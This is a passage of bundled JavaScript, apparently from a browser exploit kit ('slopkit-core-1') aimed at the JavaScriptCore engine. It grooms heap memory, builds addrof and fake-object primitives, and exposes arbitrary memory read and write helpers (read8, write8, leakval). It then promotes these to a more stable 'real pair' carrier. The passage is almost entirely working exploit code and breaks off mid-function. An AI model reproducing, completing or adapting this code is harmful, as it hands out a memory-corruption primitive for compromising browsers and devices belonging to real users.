    var fakeChars = copiedLength >= 8 ? copiedLength - 8 : 0;
    var sourceCovered = fakeChars * 2 <= CARRIER_BYTES;
    var requiredSourceBytes = fakeChars * 2;
    var minimumSlots = Math.ceil(requiredSourceBytes / 8);
    emit("ADDROF-COVERAGE", "chars=".concat(copiedLength, "-need=").concat(requiredSourceBytes, "-have=").concat(CARRIER_BYTES, "-minSlots=").concat(minimumSlots));
    emit("ADDROF-RETURNED", REVISION);
    emit("ADDROF-COPY", "chars=".concat(copiedLength, "-source-covered=").concat(sourceCovered));
    emit("ADDROF-POINTERS", "HOST=".concat(hex(a0), "-TARGET=").concat(hex(b0), "-HOST2=").concat(hex(a1), "-TARGET2=").concat(hex(b1)));
    if (!(repeated && distinct && plausible && sourceCovered)) {
      finishEarlySafeAttempt("ADDROF-FAIL", "repeat=".concat(repeated, "-distinct=").concat(distinct, "-plausible=").concat(plausible, "-covered=").concat(sourceCovered, "-minSlots=").concat(minimumSlots), "addrof-validation");
      return;
    }
    capturedString = null;
    capturedWords = null;
    preparedSymbolObject = null;
    leakedScope = null;
    getterCarrier = null;
    try {
      if (typeof globalThis.gc === "function") {
        globalThis.gc();
      }
    } catch (e) {}
    hostAddress = a0;
    targetAddress = b0;
    targetAddressHigh = Math.floor(targetAddress / 4294967296);
    targetAddressLow = targetAddress - targetAddressHigh * 4294967296;
    if (targetAddressHigh < 0 || targetAddressHigh > 65535 || targetAddressLow < 0 || targetAddressLow > 4294967295 || Math.floor(targetAddressLow) !== targetAddressLow || targetAddressLow + targetAddressHigh * 4294967296 !== targetAddress) {
      finishEarlySafeAttempt("TARGET-ADDRESS-FAIL", "target=".concat(hex(targetAddress)), "target-address");
      return;
    }
    fakeAddress = hostAddress + 16;
    if (!plausibleCell(fakeAddress) || fakeAddress - hostAddress !== 16) {
      finishEarlySafeAttempt("FAKE-ADDRESS-FAIL", "host=".concat(hex(hostAddress)), "fake-address");
      return;
    }
    emit("FAKE-ADDRESS", "host=".concat(hex(hostAddress), "-fake=").concat(hex(fakeAddress), "-delta=0x10"));
    runGroomAndLoad();
  }
  function reportComposition() {
    if (compositionState < 0) {
      emit(retrySafe ? "SSV-PLACEMENT-MISS" : "LOAD-THREW", "".concat(compositionError === null || compositionError === void 0 ? void 0 : compositionError.name, ":") + String(compositionError === null || compositionError === void 0 ? void 0 : compositionError.message).slice(0, 80));
      if (!retrySafe) failed();else scheduleSafeRetry("placement-throw");
      return;
    }
    if (compositionState === 2) {
      emit("NORMAL-CLONE-MISS", "known-reference-returned=true");
      scheduleSafeRetry("normal-clone-miss");
      return;
    }
    if (compositionState === 3) {
      emit(identityResult === -1 ? "CARRIER-IDENTITY-FAIL" : zeroHeaderMiss ? "ZERO-HEADER-MISS" : retrySafe ? "COMPOSITION-LENGTH-MISS" : "VALIDATION-MISMATCH", "rw=".concat(rwHeaderOK, "-holder=").concat(holderHeaderOK, "-function=").concat(functionHeaderOK, "-native-executable=").concat(nativeExecutableHeaderOK, "-repeat=").concat(pointersRepeated, "-retry-safe=").concat(retrySafe, "-identity=").concat(identityResult, "-hex=").concat(dumpHex(rwHeader, CELL_BYTES)));
      if (!retrySafe) failed();else scheduleSafeRetry(zeroHeaderMiss ? "zero-header-miss" : "composition-length-mismatch");
      return;
    }
    if (compositionState === 0) {
      emit("NO-RESULT", "critical-load-did-not-finish");
      failed();
      return;
    }
    emit("SSV-RETURNED-CLEARED", "length=".concat(compositionLength, "-predecessor-cleared=true"));
    emit("RW-CARRIER", "sid=".concat(hex(profile.carrierSID), "-vector=").concat(hex(rwOriginalVector), "-length=").concat(hex(uint32At(rwHeader, 24)), "-mode=").concat(hex(profile.carrierMode)));
    emit("HOLDER", "cell=".concat(hex(targetAddress), "-textarea=").concat(hex(anchorElementAddress), "-markerA=").concat(hex(markerAAddress), "-markerB=").concat(hex(markerBAddress)));
    emit("JSC-PROFILE", "u8=".concat(hex(profile.carrierType), "-u8flags=").concat(hex(profile.carrierFlags), "-mode=").concat(hex(profile.carrierMode), "-obj=").concat(hex(profile.holderType), "-objflags=").concat(hex(profile.holderFlags), "-fn=").concat(hex(profile.functionType), "-fnflags=").concat(hex(profile.functionFlags), "-nx=").concat(hex(profile.nativeExecType), "-nxflags=").concat(hex(profile.nativeExecFlags)));
    emit("RW-HEADER-HEX", dumpHex(rwHeader, CELL_BYTES));
    var leakPass = rwHeaderOK && holderHeaderOK && functionHeaderOK && nativeExecutableHeaderOK && pointersRepeated && restoreObserved && compositionLength === EXPECTED_LENGTH && liveCandidate !== null;
    if (!leakPass) {
      emit("READ-PRIMITIVE-MISMATCH", "rw=".concat(rwHeaderOK, "-holder=").concat(holderHeaderOK, "-function=").concat(functionHeaderOK, "-native=").concat(nativeExecutableHeaderOK, "-repeat=").concat(pointersRepeated, "-restore=").concat(restoreObserved));
      liveCandidate = null;
      failed();
      return;
    }
    emit("READ-PRIMITIVE-PASS", "arbitrary-read-established-firmware-offsets-asserted=none");
    try {
      history.replaceState(null, "");
    } catch (_unused13) {}
    stopped = true;
    running = false;
    var resolve = settleResolve;
    settleResolve = null;
    settleReject = null;
    if (resolve !== null) resolve(buildCarrier());
  }
  function buildCarrier() {
    profile.cellSize = 32;
    return {
      aim: function aim(address) {
        if (liveCandidate === null) throw new Error("core.aim: carrier is no longer live");
        if (!plausibleAddress(address)) throw new RangeError("core.aim: implausible address ".concat(address));
        aimCarrier(liveCandidate, address);
      },
      restore: function restore() {
        if (liveCandidate === null) throw new Error("core.restore: carrier is no longer live");
        restoreCarrier(liveCandidate);
      },
      get view() {
        return rwView;
      },
      windowBytes: RW_BUFFER_SIZE,
      holder: targetHolder,
      holderAddress: targetAddress,
      leakSlotOffset: LEAK_SLOT_OFFSET,
      leakSlotAddress: targetAddress + LEAK_SLOT_OFFSET,
      setLeakSlot: function setLeakSlot(value) {
        targetHolder.q2 = value;
      },
      clearLeakSlot: function clearLeakSlot() {
        targetHolder.q2 = markerObjectA;
      },
      anchorObject: markerObjectA,
      anchorObjectAddress: markerAAddress,
      textarea: anchorElement,
      textareaAddress: anchorElementAddress,
      profile: profile,
      attempts: attemptNumber,
      validate: plausibleAddress,
      hostAddress: hostAddress,
      fakeAddress: fakeAddress,
      assertHome: function assertHome() {
        if (liveCandidate === null || rwView === null || targetView === null || rwMirror === null) return false;
        return rwView[0] === 60 && rwMirror[0] === 60 && targetView[0] === 165;
      }
    };
  }
  function establishPrimitive(options) {
    var opts = options || {};
    if (fakeReleased) return Promise.reject(new Error("core: the fake cell has been released to the real-cell pair -- establishPrimitive cannot run again in this page"));
    if (running) return Promise.reject(new Error("core: already running"));
    if (typeof BigInt !== "function" || typeof MessageChannel !== "function" || typeof Symbol !== "function" || typeof history === "undefined" || typeof history.replaceState !== "function") return Promise.reject(new Error("core: unsupported browser"));
    onEvent = typeof opts.onEvent === "function" ? opts.onEvent : null;
    criticalBarrier = typeof opts.beforeCriticalLoad === "function" ? opts.beforeCriticalLoad : defaultCriticalBarrier;
    if (criticalBarrier === defaultCriticalBarrier) ensureBarrierNode();
    attemptCeiling = typeof opts.maxAttempts === "number" && opts.maxAttempts > 0 ? opts.maxAttempts : 0;
    running = true;
    stopped = false;
    attemptNumber = 1;
    try {
      sessionStorage.removeItem(attemptKey);
    } catch (_unused14) {}
    return new Promise(function (resolve, reject) {
      settleResolve = resolve;
      settleReject = reject;
      startAttempt();
    });
  }
  function releaseFakeCell() {
    var report = {
      released: RELEASED_BINDINGS.slice(),
      alreadyReleased: fakeReleased,
      hostAddress: hostAddress,
      fakeAddress: fakeAddress,
      historyCleared: false
    };
    if (fakeReleased) return report;
    liveCandidate = null;
    fakeHost = null;
    lengthWord = null;
    getterCarrier = null;
    leakedScope = null;
    preparedSymbolObject = null;
    capturedString = null;
    capturedWords = null;
    predecessorWords = null;
    outerGraph = null;
    fillerGraph = null;
    referenceTarget = null;
    keepAlive = null;
    try {
      history.replaceState(null, "");
      report.historyCleared = history.state === null;
    } catch (_) {}
    fakeReleased = true;
    stopped = true;
    running = false;
    retryScheduled = false;
    return report;
  }
  function fakeCellReleased() {
    return fakeReleased;
  }
  function carrierHeaderCopy() {
    return rwHeader.slice(0, CELL_BYTES);
  }
  function carrierHomeVector() {
    return rwOriginalVector;
  }
  var DRAIN_COUNT, AUTO_RETRY_DELAY_MS, K, DUPLICATE_INDEX, CONTROL_INDEX, CONTROL_INT, FILLER_BIGINTS, FILLER_OBJECTS, EXPECTED_LENGTH, CELL_BYTES, FUNCTION_BYTES, NATIVE_EXECUTABLE_BYTES, HOLDER_BYTES, FB1400_LIGHT_CORE, HX_MEM_LEVEL, HX_MEM_PROFILES, HX_MEM, CARRIER_SLOTS, CARRIER_BYTES, CAPTURE_DELAY_MS, COMPOSE_DELAY_MS, symbolToString, _gOverride, _g, DRAIN_SIZE, SLAB_SIZE, BUTTERFLY_HOLE_SIZE, SEPARATOR_SIZE, EARLY_HOLE_SIZE, GUARD_SIZE, PREDECESSOR_SIZE, FINAL_HOLE_SIZE, __CORE_MEM_ESTIMATED_BYTES, RW_BUFFER_SIZE, IDENT_OFFSET, LEAK_SLOT_INDEX, LEAK_SLOT_OFFSET, REVISION, attemptKey, burstKey, rwHeader, targetHeader, holderHeader, scratchBits, scratchBytes, scratchWords, scratchDouble, identityMagic, identityBytes, attemptNumber, attemptCeiling, keepIndex, stopped, keepAlive, onEvent, criticalBarrier, settleResolve, settleReject, running, referenceTarget, rwBuffer, rwView, rwMirror, targetBuffer, targetView, nativeTarget, fakeHost, lengthWord, anchorElement, markerObjectA, markerObjectB, targetHolder, holderGuardA, holderGuardB, fillerGraph, outerGraph, leakedScope, getterCarrier, preparedSymbolObject, capturedString, capturedWords, copiedLength, captureState, captureError, hostAddress, fakeAddress, predecessorWords, pointerLow, pointerHigh, targetAddress, targetAddressLow, targetAddressHigh, nativeTargetAddress, anchorElementAddress, markerAAddress, markerBAddress, rwOriginalVector, rwHeaderOK, holderHeaderOK, functionHeaderOK, nativeExecutableHeaderOK, functionStructureID, nativeExecutableStructureID, executableAddress, nativeFunctionAddress, nativeConstructorAddress, pointersRepeated, restoreObserved, retrySafe, retryScheduled, attemptPersisted, candidateEverReturned, candidateMutationStarted, zeroHeaderMiss, identityResult, compositionState, compositionLength, compositionError, liveCandidate, fakeReleased, UNSEEN, profile, barrierNode, RELEASED_BINDINGS;
  var init_core = __esm({
    "src/core.js": function src_coreJs() {
      DRAIN_COUNT = 512;
      AUTO_RETRY_DELAY_MS = 50;
      K = 2;
      DUPLICATE_INDEX = 2;
      CONTROL_INDEX = 65535;
      CONTROL_INT = -64e3;
      FILLER_BIGINTS = K - 1;
      FILLER_OBJECTS = 65534 - K;
      EXPECTED_LENGTH = 327681;
      CELL_BYTES = 48;
      FUNCTION_BYTES = 32;
      NATIVE_EXECUTABLE_BYTES = 56;
      HOLDER_BYTES = 64;
      FB1400_LIGHT_CORE = new URLSearchParams(location.search).get("hx1400") !== "0";
      HX_MEM_LEVEL = function () {
        if (!FB1400_LIGHT_CORE) return 0;
        try {
          var q = new URLSearchParams(location.search).get("mem");
          var n = parseInt(q || "1", 10);
          if (Number.isFinite(n) && n >= 1 && n <= 5) {
            return n;
          }
        } catch (e) {}
        return 2;
      }();
      HX_MEM_PROFILES = [null, {
        name: "mem1-balanced",
        slots: 3e6,
        drain: 48,
        drainsz: 32768,
        slab: 3145728,
        bfly: 393216,
        sep: 32768,
        early: 393216,
        guard: 458752,
        pred: 393216,
        final: 393216
      }, {
        name: "mem2-low",
        slots: 15e5,
        drain: 24,
        drainsz: 32768,
        slab: 2097152,
        bfly: 262144,
        sep: 32768,
        early: 262144,
        guard: 327680,
        pred: 262144,
        final: 262144
      }, {
        name: "mem3-verylow",
        slots: 8e5,
        drain: 12,
        drainsz: 16384,
        slab: 1048576,
        bfly: 196608,
        sep: 16384,
        early: 196608,
        guard: 262144,
        pred: 196608,
        final: 196608
      }, {
        name: "mem4-minimum",
        slots: 5e5,
        drain: 8,
        drainsz: 16384,
        slab: 1048576,
        bfly: 131072,
        sep: 16384,
        early: 131072,
        guard: 196608,
        pred: 131072,
        final: 131072
      }, {
        name: "mem5-extreme",
        slots: 25e4,
        drain: 4,
        drainsz: 16384,
        slab: 65536,
        bfly: 65536,
        sep: 16384,
        early: 65536,
        guard: 98304,
        pred: 65536,
        final: 65536
      }];
      HX_MEM = HX_MEM_PROFILES[HX_MEM_LEVEL] || null;
      CARRIER_SLOTS = function () {
        try {
          var q = new URLSearchParams(location.search).get("slots");
          var n = q ? parseInt(q, 10) : 0;
          if (n >= 1e5 && n <= 4e7) return n;
        } catch (e) {}
        if (FB1400_LIGHT_CORE) return 91e5;
        return HX_MEM ? HX_MEM.slots : 12e6;
      }();
      CARRIER_BYTES = CARRIER_SLOTS * 8;
      CAPTURE_DELAY_MS = 50;
      COMPOSE_DELAY_MS = 100;
      symbolToString = Symbol.prototype.toString;
      _gOverride = function () {
        var out = {};
        try {
          var q = new URLSearchParams(location.search).getAll("g");
          var _iterator2 = _createForOfIteratorHelper(q),
            _step2;
          try {
            for (_iterator2.s(); !(_step2 = _iterator2.n()).done;) {
              var item = _step2.value;
              var _item$split = item.split(":"),
                _item$split2 = _slicedToArray(_item$split, 2),
                k = _item$split2[0],
                v2 = _item$split2[1];
              var n = v2 && v2.startsWith("0x") ? parseInt(v2, 16) : parseInt(v2, 10);
              if (k && n > 0) out[k] = n;
            }
          } catch (err) {
            _iterator2.e(err);
          } finally {
            _iterator2.f();
          }
        } catch (e) {}
        return out;
      }();
      _g = function _g(name, dflt) {
        return typeof _gOverride[name] === "number" ? _gOverride[name] : dflt;
      };
      if (typeof _gOverride.drain === "number") {
        DRAIN_COUNT = _gOverride.drain;
      } else if (HX_MEM) {
        DRAIN_COUNT = HX_MEM.drain;
      }
      DRAIN_SIZE = _g("drainsz", HX_MEM ? HX_MEM.drainsz : 65536);
      SLAB_SIZE = _g("slab", HX_MEM ? HX_MEM.slab : 4194304);
      BUTTERFLY_HOLE_SIZE = _g("bfly", HX_MEM ? HX_MEM.bfly : 528384);
      SEPARATOR_SIZE = _g("sep", HX_MEM ? HX_MEM.sep : 65536);
      EARLY_HOLE_SIZE = _g("early", HX_MEM ? HX_MEM.early : 458752);
      GUARD_SIZE = _g("guard", HX_MEM ? HX_MEM.guard : 589824);
      PREDECESSOR_SIZE = _g("pred", HX_MEM ? HX_MEM.pred : 524288);
      FINAL_HOLE_SIZE = _g("final", HX_MEM ? HX_MEM.final : 524288);
      __CORE_MEM_ESTIMATED_BYTES = CARRIER_BYTES + DRAIN_COUNT * DRAIN_SIZE + SLAB_SIZE + BUTTERFLY_HOLE_SIZE * 2 + SEPARATOR_SIZE + EARLY_HOLE_SIZE + GUARD_SIZE + PREDECESSOR_SIZE + FINAL_HOLE_SIZE;
      globalThis.__CORE_MEM_INFO = Object.freeze({
        hx1400: FB1400_LIGHT_CORE,
        memLevel: HX_MEM_LEVEL,
        profile: HX_MEM ? HX_MEM.name : null,
        slots: CARRIER_SLOTS,
        carrierBytes: CARRIER_BYTES,
        drainCount: DRAIN_COUNT,
        drainSize: DRAIN_SIZE,
        slabSize: SLAB_SIZE,
        estimatedBytes: __CORE_MEM_ESTIMATED_BYTES
      });
      RW_BUFFER_SIZE = 256;
      IDENT_OFFSET = 32;
      LEAK_SLOT_INDEX = 2;
      LEAK_SLOT_OFFSET = 16 + 8 * LEAK_SLOT_INDEX;
      REVISION = "slopkit-core-1";
      attemptKey = "".concat(REVISION, ":attempts");
      burstKey = "".concat(REVISION, ":burst");
      rwHeader = new Uint8Array(CELL_BYTES);
      targetHeader = new Uint8Array(NATIVE_EXECUTABLE_BYTES);
      holderHeader = new Uint8Array(HOLDER_BYTES);
      scratchBits = new ArrayBuffer(8);
      scratchBytes = new Uint8Array(scratchBits);
      scratchWords = new Uint32Array(scratchBits);
      scratchDouble = new Float64Array(scratchBits);
      identityMagic = new Uint8Array([90, 165, 195, 60, 222, 173, 190, 239]);
      identityBytes = new Uint8Array(8);
      attemptNumber = 0;
      attemptCeiling = 0;
      keepIndex = 0;
      stopped = false;
      keepAlive = null;
      onEvent = null;
      criticalBarrier = null;
      settleResolve = null;
      settleReject = null;
      running = false;
      referenceTarget = null;
      rwBuffer = null;
      rwView = null;
      rwMirror = null;
      targetBuffer = null;
      targetView = null;
      nativeTarget = parseInt;
      fakeHost = null;
      lengthWord = null;
      anchorElement = null;
      markerObjectA = null;
      markerObjectB = null;
      targetHolder = null;
      holderGuardA = null;
      holderGuardB = null;
      fillerGraph = null;
      outerGraph = null;
      leakedScope = null;
      getterCarrier = null;
      preparedSymbolObject = null;
      capturedString = null;
      capturedWords = null;
      copiedLength = 0;
      captureState = 0;
      captureError = null;
      hostAddress = NaN;
      fakeAddress = NaN;
      predecessorWords = null;
      pointerLow = 0;
      pointerHigh = 0;
      targetAddress = NaN;
      targetAddressLow = 0;
      targetAddressHigh = 0;
      nativeTargetAddress = NaN;
      anchorElementAddress = NaN;
      markerAAddress = NaN;
      markerBAddress = NaN;
      rwOriginalVector = NaN;
      rwHeaderOK = false;
      holderHeaderOK = false;
      functionHeaderOK = false;
      nativeExecutableHeaderOK = false;
      functionStructureID = 0;
      nativeExecutableStructureID = 0;
      executableAddress = NaN;
      nativeFunctionAddress = NaN;
      nativeConstructorAddress = NaN;
      pointersRepeated = false;
      restoreObserved = false;
      retrySafe = false;
      retryScheduled = false;
      attemptPersisted = false;
      candidateEverReturned = false;
      candidateMutationStarted = false;
      zeroHeaderMiss = false;
      identityResult = 0;
      compositionState = 0;
      compositionLength = 0;
      compositionError = null;
      liveCandidate = null;
      fakeReleased = false;
      UNSEEN = -1;
      profile = {
        carrierSID: UNSEEN,
        carrierType: UNSEEN,
        carrierFlags: UNSEEN,
        carrierMode: UNSEEN,
        carrierByte28: UNSEEN,
        holderSID: UNSEEN,
        holderType: UNSEEN,
        holderFlags: UNSEEN,
        functionSID: UNSEEN,
        functionType: UNSEEN,
        functionFlags: UNSEEN,
        nativeExecSID: UNSEEN,
        nativeExecType: UNSEEN,
        nativeExecFlags: UNSEEN,
        cellSize: UNSEEN,
        vectorOffset: 16,
        inlineSlotOffset: 16,
        butterflyOffset: 8,
        vectorOffsetMeasured: false
      };
      barrierNode = null;
      RELEASED_BINDINGS = ["liveCandidate", "fakeHost", "lengthWord", "getterCarrier", "leakedScope", "preparedSymbolObject", "capturedString", "capturedWords", "predecessorWords", "outerGraph", "fillerGraph", "referenceTarget", "keepAlive"];
    }
  });
  function zeroFill(number, width) {
    width -= number.toString().length;
    if (width > 0) {
      return new Array(width + (/\./.test(number) ? 2 : 1)).join("0") + number;
    }
    return number + "";
  }
  function int64(low, hi) {
    this.low = low >>> 0;
    this.hi = hi >>> 0;
    this.backing = null;
    this.add32inplace = function (val) {
      var new_lo = ((this.low >>> 0) + val & 4294967295) >>> 0;
      var new_hi = this.hi >>> 0;
      if (new_lo < this.low) {
        new_hi++;
      }
      this.hi = new_hi;
      this.low = new_lo;
      if (this.backing !== null) {
        if (this.backing.byteLength < val) {
          throw new Error("int64.add32inplace: overflow");
        }
        this.backing = new Uint8Array(this.backing.buffer, val, this.backing.byteLength - val);
      }
    };
    this.add32 = function (val) {
      var new_lo = ((this.low >>> 0) + val & 4294967295) >>> 0;
      var new_hi = this.hi >>> 0;
      if (new_lo < this.low) {
        new_hi++;
      }
      var ret = new int64(new_lo, new_hi);
      if (this.backing !== null) {
        if (this.backing.byteLength < val) {
          throw new Error("int64.add32: overflow");
        }
        ret.backing = new Uint8Array(this.backing.buffer, val, this.backing.byteLength - val);
      }
      return ret;
    };
    this.sub32 = function (val) {
      var new_lo = ((this.low >>> 0) - val & 4294967295) >>> 0;
      var new_hi = this.hi >>> 0;
      if (new_lo > this.low & 4294967295) {
        new_hi--;
      }
      return new int64(new_lo, new_hi);
    };
    this.sub32inplace = function (val) {
      var new_lo = ((this.low >>> 0) - val & 4294967295) >>> 0;
      var new_hi = this.hi >>> 0;
      if (new_lo > this.low & 4294967295) {
        new_hi--;
      }
      this.hi = new_hi;
      this.low = new_lo;
    };
    this.and32 = function (val) {
      var new_lo = this.low & val;
      var new_hi = this.hi;
      return new int64(new_lo, new_hi);
    };
    this.and64 = function (vallo, valhi) {
      var new_lo = this.low & vallo;
      var new_hi = this.hi & valhi;
      return new int64(new_lo, new_hi);
    };
    this.toString = function () {
      var radix = arguments.length > 0 && arguments[0] !== undefined ? arguments[0] : 16;
      var lo_str = (this.low >>> 0).toString(radix);
      var hi_str = (this.hi >>> 0).toString(radix);
      if (this.hi == 0) {
        return lo_str;
      } else {
        var width = radix === 16 ? 8 : Math.ceil(32 / Math.log2(radix));
        lo_str = zeroFill(lo_str, width);
      }
      return hi_str + lo_str;
    };
    return this;
  }
  var init_int64 = __esm({
    "src/int64.js": function src_int64Js() {
      globalThis.int64 = int64;
    }
  });
  function toI64(x) {
    if (x instanceof int64) return x;
    if (typeof x === "number") {
      if (!Number.isFinite(x) || Math.floor(x) !== x || x < 0) throw new TypeError("mem: bad numeric address ".concat(x));
      var hi = Math.floor(x / 4294967296);
      return new int64(x - hi * 4294967296, hi);
    }
    if (x !== null && _typeof(x) === "object" && "low" in x) return new int64(x.low, "hi" in x ? x.hi : x.high);
    throw new TypeError("mem: bad address");
  }
  function addrNumber(x) {
    var a = toI64(x);
    if (a.hi > 65535) throw new RangeError("mem: non-canonical address 0x".concat(a.toString()));
    return a.hi * 4294967296 + a.low;
  }
  function aimFor(addrLike, size) {
    var address = addrNumber(addrLike);
    if (size > carrier.windowBytes) throw new RangeError("mem: ".concat(size, " exceeds the ").concat(carrier.windowBytes, "-byte window"));
    carrier.aim(address);
    return address;
  }
  function valueLow32(value, who) {
    if (typeof value === "number") {
      if (!Number.isFinite(value) || Math.floor(value) !== value) throw new TypeError("".concat(who, ": non-integer value ").concat(value));
      return value >>> 0;
    }
    if (value instanceof int64) return value.low >>> 0;
    if (value !== null && _typeof(value) === "object" && "low" in value) return toI64(value).low >>> 0;
    throw new TypeError("".concat(who, ": value must be a number or an int64"));
  }
  function read1(addr) {
    aimFor(addr, 1);
    try {
      return carrier.view[0];
    } finally {
      carrier.restore();
    }
  }
  function read2(addr) {
    aimFor(addr, 2);
    try {
      var v2 = carrier.view;
      return v2[0] | v2[1] << 8;
    } finally {
      carrier.restore();
    }
  }
  function read4(addr) {
    aimFor(addr, 4);
    try {
      var v2 = carrier.view;
      return (v2[0] | v2[1] << 8 | v2[2] << 16 | v2[3] << 24) >>> 0;
    } finally {
      carrier.restore();
    }
  }
  function read8(addr) {
    var lo, hi;
    aimFor(addr, 8);
    try {
      var v2 = carrier.view;
      lo = (v2[0] | v2[1] << 8 | v2[2] << 16 | v2[3] << 24) >>> 0;
      hi = (v2[4] | v2[5] << 8 | v2[6] << 16 | v2[7] << 24) >>> 0;
    } finally {
      carrier.restore();
    }
    return new int64(lo, hi);
  }
  function write1(addr, value) {
    var v2 = valueLow32(value, "mem.write1") & 255;
    aimFor(addr, 1);
    try {
      carrier.view[0] = v2;
    } finally {
      carrier.restore();
    }
  }
  function write2(addr, value) {
    var v2 = valueLow32(value, "mem.write2") & 65535;
    aimFor(addr, 2);
    try {
      var view = carrier.view;
      view[0] = v2 & 255;
      view[1] = v2 >>> 8 & 255;
    } finally {
      carrier.restore();
    }
  }
  function write4(addr, value) {
    var v2 = valueLow32(value, "mem.write4");
    aimFor(addr, 4);
    try {
      var view = carrier.view;
      view[0] = v2 & 255;
      view[1] = v2 >>> 8 & 255;
      view[2] = v2 >>> 16 & 255;
      view[3] = v2 >>> 24 & 255;
    } finally {
      carrier.restore();
    }
  }
  function write8(addr, value) {
    var lo, hi;
    if (value instanceof int64) {
      lo = value.low >>> 0;
      hi = value.hi >>> 0;
    } else if (typeof value === "number") {
      if (!Number.isFinite(value) || Math.floor(value) !== value) throw new TypeError("mem.write8: non-integer value ".concat(value));
      if (value < 0) {
        if (value < -2147483648) throw new RangeError("mem.write8: value ".concat(value, " below int32 range"));
        lo = value >>> 0;
        hi = 4294967295;
      } else if (value <= 4294967295) {
        lo = value >>> 0;
        hi = 0;
      } else {
        throw new RangeError("mem.write8: ".concat(value, " exceeds 32 bits -- pass an int64"));
      }
    } else if (value !== null && _typeof(value) === "object" && "low" in value) {
      var n = toI64(value);
      lo = n.low;
      hi = n.hi;
    } else {
      throw new TypeError("mem.write8: value must be int64 or number");
    }
    aimFor(addr, 8);
    try {
      var view = carrier.view;
      view[0] = lo & 255;
      view[1] = lo >>> 8 & 255;
      view[2] = lo >>> 16 & 255;
      view[3] = lo >>> 24 & 255;
      view[4] = hi & 255;
      view[5] = hi >>> 8 & 255;
      view[6] = hi >>> 16 & 255;
      view[7] = hi >>> 24 & 255;
    } finally {
      carrier.restore();
    }
  }
  function leakval(obj) {
    if (obj === null || _typeof(obj) !== "object" && typeof obj !== "function") throw new TypeError("mem.leakval: not an object");
    carrier.setLeakSlot(obj);
    var lo, hi;
    try {
      aimFor(carrier.leakSlotAddress, 8);
      try {
        var v2 = carrier.view;
        lo = (v2[0] | v2[1] << 8 | v2[2] << 16 | v2[3] << 24) >>> 0;
        hi = (v2[4] | v2[5] << 8 | v2[6] << 16 | v2[7] << 24) >>> 0;
      } finally {
        carrier.restore();
      }
    } finally {
      carrier.clearLeakSlot();
    }
    if (hi > 65535 || lo === 0 && hi === 0 || (lo & 7) !== 0) throw new Error("mem.leakval: implausible cell 0x".concat(new int64(lo, hi).toString()));
    return new int64(lo, hi);
  }
  function readInto(dest, addr, count) {
    var base = addrNumber(addr);
    var done = 0;
    while (done < count) {
      var chunk = Math.min(count - done, carrier.windowBytes);
      aimFor(base + done, chunk);
      try {
        for (var i = 0; i < chunk; ++i) dest[done + i] = carrier.view[i];
      } finally {
        carrier.restore();
      }
      done += chunk;
    }
    return dest;
  }
  function u32At(bytes, offset) {
    return (bytes[offset] | bytes[offset + 1] << 8 | bytes[offset + 2] << 16 | bytes[offset + 3] << 24) >>> 0;
  }
  function low48At2(bytes, offset) {
    return bytes[offset] + bytes[offset + 1] * 256 + bytes[offset + 2] * 65536 + bytes[offset + 3] * 16777216 + bytes[offset + 4] * 4294967296 + bytes[offset + 5] * 1099511627776;
  }
  function canonical48(bytes, offset) {
    return bytes[offset + 6] === 0 && bytes[offset + 7] === 0;
  }
  function sameBytes2(left, right, count) {
    for (var i = 0; i < count; ++i) {
      if (left[i] !== right[i]) return false;
    }
    return true;
  }
  function hexOf(bytes, count) {
    var out = "";
    for (var i = 0; i < count; ++i) out += (bytes[i] & 255).toString(16).padStart(2, "0");
    return out;
  }
  function pairAim(address) {
    var high = Math.floor(address / 4294967296);
    pairScratchWords[0] = address - high * 4294967296;
    pairScratchWords[1] = high;
    for (var i = 0; i < 8; ++i) mainView[pairVectorOffset + i] = pairScratchBytes[i];
  }
  function pairRestore() {
    for (var i = 0; i < 8; ++i) mainView[pairVectorOffset + i] = workerOriginalVector[i];
  }
  function buildPairCarrier(fake) {
    var validate = fake.validate;
    return {
      aim: function aim(address) {
        if (mainView === null || workerView === null) throw new Error("mem.pair.aim: the pair has been dropped");
        if (!validate(address)) throw new RangeError("mem.pair.aim: implausible address ".concat(address));
        pairAim(address);
      },
      restore: function restore() {
        if (mainView === null) throw new Error("mem.pair.restore: the pair has been dropped");
        pairRestore();
      },
      get view() {
        return workerView;
      },
      windowBytes: WORKER_BUFFER_SIZE,
      holder: fake.holder,
      holderAddress: fake.holderAddress,
      leakSlotOffset: fake.leakSlotOffset,
      leakSlotAddress: fake.leakSlotAddress,
      setLeakSlot: fake.setLeakSlot,
      clearLeakSlot: fake.clearLeakSlot,
      anchorObject: fake.anchorObject,
      anchorObjectAddress: fake.anchorObjectAddress,
      textarea: fake.textarea,
      textareaAddress: fake.textareaAddress,
      profile: fake.profile,
      attempts: fake.attempts,
      validate: validate,
      hostAddress: fake.hostAddress,
      fakeAddress: fake.fakeAddress,
      pair: pairStatus,
      assertHome: function assertHome() {
        if (workerView === null || workerMirror === null) return false;
        return workerView[0] === HOME_BYTE && workerMirror[0] === HOME_BYTE;
      }
    };
  }
  function brokenCarrier(why) {
    var die = function die() {
      throw new Error("mem: the primitive is disabled -- the promotion failed and its rollback did not verify (".concat(why, ")"));
    };
    return {
      aim: die,
      restore: die,
      setLeakSlot: die,
      clearLeakSlot: die,
      get view() {
        return die();
      },
      get windowBytes() {
        return die();
      },
      get leakSlotAddress() {
        return die();
      },
      validate: function validate() {
        return false;
      },
      assertHome: function assertHome() {
        return false;
      },
      profile: null,
      pair: pairStatus
    };
  }
  function proveMagic(note, who, slot, at, expected, context2) {
    var target = toI64(at);
    var record = {
      at: target,
      expected: hexOf(expected, 8),
      found: null,
      pass: false
    };
    pairStatus[slot] = record;
    readInto(identityBytes2, at, 8);
    record.found = hexOf(identityBytes2, 8);
    record.pass = sameBytes2(identityBytes2, expected, 8);
    note("PAIR-IDENTITY-".concat(who.toUpperCase()), "at=0x".concat(target.toString(), "-found=").concat(record.found, "-expected=").concat(record.expected, "-pass=").concat(record.pass, "-").concat(context2));
    if (!record.pass) throw new Error("mem.promote: ".concat(who, " identity failed -- read ").concat(record.found, " at 0x").concat(target.toString(), ", expected ").concat(record.expected, " (").concat(context2, ")"));
    return record;
  }
  function promoteToRealPair(onEvent2) {
    var note = function note(tag, detail) {
      pairStatus.stage = tag;
      if (typeof onEvent2 === "function") {
        try {
          onEvent2(tag, detail === void 0 ? "" : String(detail));
        } catch (_unused15) {}
      }
    };
    if (pairStatus.promoted) throw new Error("mem.promote: already promoted");
    if (carrier === null || typeof carrier.aim !== "function") throw new TypeError("mem.promote: no carrier");
    if (fakeCellReleased()) throw new Error("mem.promote: core.js already released the fake cell");
    var fake = carrier;
    var profile2 = fake.profile;
